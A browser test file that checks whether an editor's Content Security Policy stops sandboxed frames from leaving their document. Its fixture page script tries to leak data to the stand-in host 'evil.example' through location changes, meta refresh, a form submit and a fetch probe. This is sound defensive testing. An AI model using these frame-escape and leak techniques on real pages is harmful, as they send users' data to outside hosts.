/**
 * The frame navigation boundary (14 · Security) in a real browser: the test document is served
 * with the editor's CSP (Vite `server.headers`), frames run the real runtime, and every request to
 * the attacker's host is observed by the browser context.
 */
import { editorCsp } from "@virta/render/csp";
import { frameShellUrl } from "@virta/render/frame-shell";
import { PROTOCOL_CHANNEL } from "@virta/runtime/protocol";
import { afterEach, beforeEach, describe, expect, inject, it } from "vitest";
import { commands } from "vitest/browser";
import { resolveRenderOrigin } from "./frame-env";
import { inlineRuntimeDocument } from "./frame-test-utils";
import { createFrameHost, type FrameHost } from "./FrameHost";

declare module "vitest/browser" {
  interface BrowserCommands {
    watchHost: (host: string) => Promise<void>;
    requestsTo: (host: string) => Promise<string[]>;
  }
}

const EVIL_HOST = "evil.example";
const runtime = inject("runtimeBundle");

/** Page code that leaves its document in the way the test asks for. */
const PAGE_JS = `
addEventListener("message", (event) => {
  const attack = event.data && event.data.attack;
  if (attack === "location") {
    location.href = "https://${EVIL_HOST}/?leak=location";
  } else if (attack === "meta") {
    const meta = document.createElement("meta");
    meta.httpEquiv = "refresh";
    meta.content = "0;url=https://${EVIL_HOST}/?leak=meta";
    document.head.append(meta);
  } else if (attack === "form") {
    const form = document.createElement("form");
    form.action = "https://${EVIL_HOST}/";
    form.method = "get";
    form.target = "_self";
    const input = document.createElement("input");
    input.name = "leak";
    input.value = "form";
    form.append(input);
    document.body.append(form);
    form.submit();
  } else if (attack === "busy") {
    const end = Date.now() + 3000;
    while (Date.now() < end) {}
  } else if (attack === "fetch") {
    fetch("https://${EVIL_HOST}/?probe=fetch", { mode: "no-cors" });
  }
});
`;

type Mounted = {
  host: FrameHost;
  iframe: HTMLIFrameElement;
  /** `ready` messages the frame window posted: one per document its runtime started in. */
  readies: () => number;
  attack: (name: string) => void;
};

const cleanups: (() => void)[] = [];
afterEach(() => {
  for (const cleanup of cleanups.splice(0)) cleanup();
});

/**
 * A frame with a page whose script leaves on request. The page document has no CSP of its own
 * here, so only the editor's policy stands between it and the attacker's host.
 */
async function mountFrame(): Promise<Mounted> {
  const iframe = document.createElement("iframe");
  let readies = 0;
  const onMessage = (event: MessageEvent) => {
    const data: unknown = event.data;
    if (
      event.source === iframe.contentWindow &&
      typeof data === "object" &&
      data !== null &&
      "channel" in data &&
      data.channel === PROTOCOL_CHANNEL &&
      "type" in data &&
      data.type === "ready"
    ) {
      readies += 1;
    }
  };
  window.addEventListener("message", onMessage);
  document.body.append(iframe);
  const host = createFrameHost({
    iframe,
    compose: (input) => inlineRuntimeDocument(runtime, input),
    navigationCheckMs: 500,
  });
  host.update({ source: { html: "<main>page</main>", css: "", managedCss: "", js: PAGE_JS } });
  cleanups.push(() => {
    host.dispose();
    window.removeEventListener("message", onMessage);
    iframe.remove();
  });
  await expect.poll(() => readies).toBe(1);
  return {
    host,
    iframe,
    readies: () => readies,
    attack: (name) => iframe.contentWindow?.postMessage({ attack: name }, "*"),
  };
}

/** `frame-src` violations the editor document reported for the attacker's host. */
function watchViolations(): string[] {
  const blocked: string[] = [];
  const onViolation = (event: SecurityPolicyViolationEvent) => {
    if (event.effectiveDirective === "frame-src") blocked.push(event.blockedURI);
  };
  document.addEventListener("securitypolicyviolation", onViolation);
  cleanups.push(() => {
    document.removeEventListener("securitypolicyviolation", onViolation);
  });
  return blocked;
}

describe("frame navigation boundary", () => {
  beforeEach(async () => {
    await commands.watchHost(EVIL_HOST);
  });

  it("serves the editor document with the editor CSP", async () => {
    const response = await fetch(location.href);
    // The browser test runner frames the app, so it relaxes `frame-ancestors` (and drops
    // X-Frame-Options); scripts/editor-csp.test.ts checks what the servers send.
    const policy = response.headers.get("content-security-policy") ?? "";
    const shellUrl = frameShellUrl(resolveRenderOrigin(import.meta.env));
    expect(policy.startsWith(`${editorCsp(shellUrl)};`)).toBe(true);
  });

  it("observes requests frames make to the attacker's host", async () => {
    const frame = await mountFrame();
    frame.attack("fetch");
    await expect
      .poll(() => commands.requestsTo(EVIL_HOST))
      .toContain(`https://${EVIL_HOST}/?probe=fetch`);
  });

  it("leaves a frame busy for 3 s alone", async () => {
    const frame = await mountFrame();
    frame.attack("busy");
    // Well past the 500 ms check: a busy page is not taken for a navigated one.
    await new Promise((resolve) => setTimeout(resolve, 4000));
    expect(frame.readies()).toBe(1);
    expect(frame.host.getState().navigated).toBe(false);
  }, 15_000);

  it.each([
    ["location", "location.href"],
    ["meta", "a meta refresh"],
    ["form", "a form with target _self"],
  ])("blocks %s navigation (%s) without a request and restores the frame", async (attack) => {
    const violations = watchViolations();
    const frame = await mountFrame();
    expect(frame.host.getState().navigated).toBe(false);

    frame.attack(attack);
    await expect.poll(() => violations).toContainEqual(expect.stringContaining(EVIL_HOST));
    // The host notices the frame no longer runs its document, loads it again and flags it.
    await expect.poll(() => frame.host.getState().navigated).toBe(true);
    await expect.poll(() => frame.readies()).toBe(2);

    expect(await commands.requestsTo(EVIL_HOST)).toEqual([]);
  });
});
